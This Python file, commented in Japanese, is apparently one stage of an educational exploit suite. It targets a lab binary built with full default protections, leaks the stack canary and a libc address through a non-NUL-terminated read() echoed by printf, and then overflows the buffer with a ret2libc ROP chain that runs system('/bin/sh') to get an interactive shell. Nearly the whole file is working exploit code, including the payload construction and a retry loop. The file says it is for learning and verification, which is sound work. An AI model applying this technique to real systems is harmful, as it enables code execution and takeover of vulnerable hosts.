"""hello_read (scanf の代わりに read(0,buf,512) を使った版) に対する PoC（exploit_read.py の段階）。

対象: cc -Wall -o hello_read hello_read.c
      → Full RELRO / Stack Canary / NX / PIE + ASLR（デフォルト防御フル）

hello.c と違うのは入力 API だけ:  scanf("%s",buf) → read(0,buf,512)。
出力は hello.c と同じ「安全な」 printf("%s\n", buf)。書式文字列バグは無い。

ポイント: scanf("%s") は読み込んだトークンを必ず NUL 終端するので、
カナリアの LSB(0x00) を上書きしても直後に NUL が入り、leak が止まる
(exploit_default.py で確認済み)。ところが read() は NUL 終端しない。
よって「buf の末尾に NUL を置かずに溢れさせる」と、安全な echo のはずの
printf("%s") が buf の先（カナリア・saved RIP=libc）まで読み出して漏らす。

手順:
  1) read で 265 バイト書く → buf[264]=canary LSB を上書き。printf が
     canary[1..7] を漏らす → カナリア確定（LSB は常に 0x00）。
  2) read で 280 バイト書く → canary/rbp を潰しつつ saved RIP(=libc) を漏らす
     → 実行プロセスの /proc/<pid>/maps から libc base を引き、漏れた値が libc 内かを検算する。
  3) 正しいカナリアを埋めて溢れさせ、saved RIP に ret2libc(system("/bin/sh"))。
  4) PTY ソフト EOF で発火 → fd 0 は開いたまま → 対話シェル。

「メモリ破壊バグは同じでも、入力 API を read にしただけで leak 口が開く」例。
学習・検証目的のみ。
"""
from .common import *

from . import marker as stage_marker




BIN = "hello_read"
OFF_CANARY = 264
OFF_RIP = 280
# libc のベースはこの段階では /proc/<pid>/maps から取る（定数は使わない）
# read(2) は空白を切らないので common.WS と異なり行終端(\n)と VEOF(\x04)だけ避ける
PTY_READ_BAD = frozenset(b"\n\x04")






def _send_chunk(master_fd, data):
    """canonical PTY に data を送り、Ctrl-D で read(2) に引き渡してから 1 行読む。"""
    os.write(master_fd, data)
    time.sleep(0.05)
    os.write(master_fd, b"\x04")  # VEOF: 溜まった data を read に渡す(EOF にはならない)
    time.sleep(0.05)
    return read_for(master_fd, 0.25).split(b"\n")[0]


def attempt(libc):
    """read() の非 NUL 終端で canary と libc 戻り先を漏らし ret2libc でシェル起動を試みる。"""
    master_fd, slave_fd = pty.openpty()
    set_tty_canonical(slave_fd)   # ^D を EOF として使う（raw だと read が 0 を返さない）
    p = subprocess.Popen(argv(BIN), stdin=slave_fd, stdout=slave_fd, stderr=slave_fd, close_fds=True, start_new_session=True)
    # 親は slave を持たない。持ち続けると子が死んでも master に EOF/EIO が来ず、
    # read_for が自分のタイムアウトまで待ってしまう（実測: 子の死後 180 秒 blocked）。
    os.close(slave_fd)

    try:
        # 1) canary リーク: buf[264]=LSB を 'B' で上書き、後続 7 バイト（canary[1..7]）を漏らす
        echo = _send_chunk(master_fd, b"A" * OFF_CANARY + b"B")
        if len(echo) < OFF_CANARY + 1 + 7:
            return None, "canary leak short"
        canary = u64(b"\x00" + echo[OFF_CANARY + 1:OFF_CANARY + 1 + 7])

        # 2) libc leak: buf を 280 バイト埋め、saved RIP(=libc) を漏らす
        echo = _send_chunk(master_fd, b"A" * OFF_RIP)
        libc_bytes = echo[OFF_RIP:OFF_RIP + 6]
        if len(libc_bytes) < 6:
            return None, "libc leak short"
        libc_ret = u64(libc_bytes.ljust(8, b"\x00"))
        libc_addr = libc_base(p.pid)      # ゲストの libc は qemu プロセスの maps から取る
        if libc_addr is None:
            return None, "no libc base"
        if not (0 <= libc_ret - libc_addr < 0x400000):
            return None, "leak outside libc"
        libc.address = libc_addr
        if libc.address & 0xFFF:
            return None, f"base unaligned {hex(libc.address)}"

        rop = ROP(libc)
        pop_rdi = rop.find_gadget(["pop rdi", "ret"])[0]
        ret = rop.find_gadget(["ret"])[0]
        system = libc.sym["system"]
        binsh = next(libc.search(b"/bin/sh\x00"))

        # 3) 正しいカナリアを埋めて溢れさせ、ret2libc system("/bin/sh")
        payload = flat_arch(
            b"A" * OFF_CANARY,
            p64(canary),
            p64(libc.address),            # saved rbp（有効な可読アドレス）
            p64(pop_rdi), p64(binsh), p64(ret), p64(system),
        )
        if any(b in PTY_READ_BAD for b in payload):
            return None, "badchars(retry)"

        os.write(master_fd, payload)
        time.sleep(0.05)
        os.write(master_fd, b"\x04")      # payload を read に渡す（echo は canary LSB=00 で停止）
        time.sleep(0.05)
        read_for(master_fd, 0.15)
        os.write(master_fd, b"\x04")      # 次の read を EOF に → ループ脱出 → main ret → ret2libc
        time.sleep(0.15)

        # 4) 対話シェル
        # ${IFS} で送る（題材の echo では "MARKER${IFS}OK" のままなので偽陽性にならない）
        os.write(master_fd, f"id;hostname;echo${{IFS}}{stage_marker(6)}${{IFS}}OK\n".encode())
        time.sleep(0.1)
        out = read_for(master_fd, 1.0, stop_on=b" OK\n")

        if f"{stage_marker(6)} OK".encode() in out or b"uid=" in out:
            return (libc.address, canary, out), None
        return None, "no shell"
    finally:
        reap(p)
        os.close(master_fd)


def main():
    libc = libc_elf()
    # 並列実行の負荷で 20 回とも外れたことがあるので、待ち時間と回数に余裕を持たせる
    for i in range(40):
        res, err = attempt(libc)
        if res:
            base, canary, out = res
            log.success("leaked canary = %#x", canary)
            log.success("libc base     = %#x", base)
            log.success("書式文字列バグ無し・read() の非 NUL 終端だけでデフォルト防御フルを破ったシェル(try %d):\n%s",
                        i, out.decode(errors="replace").strip())
            return True
        log.info("try %d: %s", i, err)
    # pwntools の log.error は例外を投げる（トレースバックで落ちる）ので failure を使う
    log.failure("40 回試してシェルに届かなかった")
    return False


def run() -> bool:
    """段階を実行して成否だけを返す（CLI が RESULT 行を出す）。

    以前は main() が成功時に None を返し、run() の「None は成功」で畳んでいたため、
    **シェルを取れていなくても PASS** していた。いまは main() が bool を返す。
    """
    return bool(main())
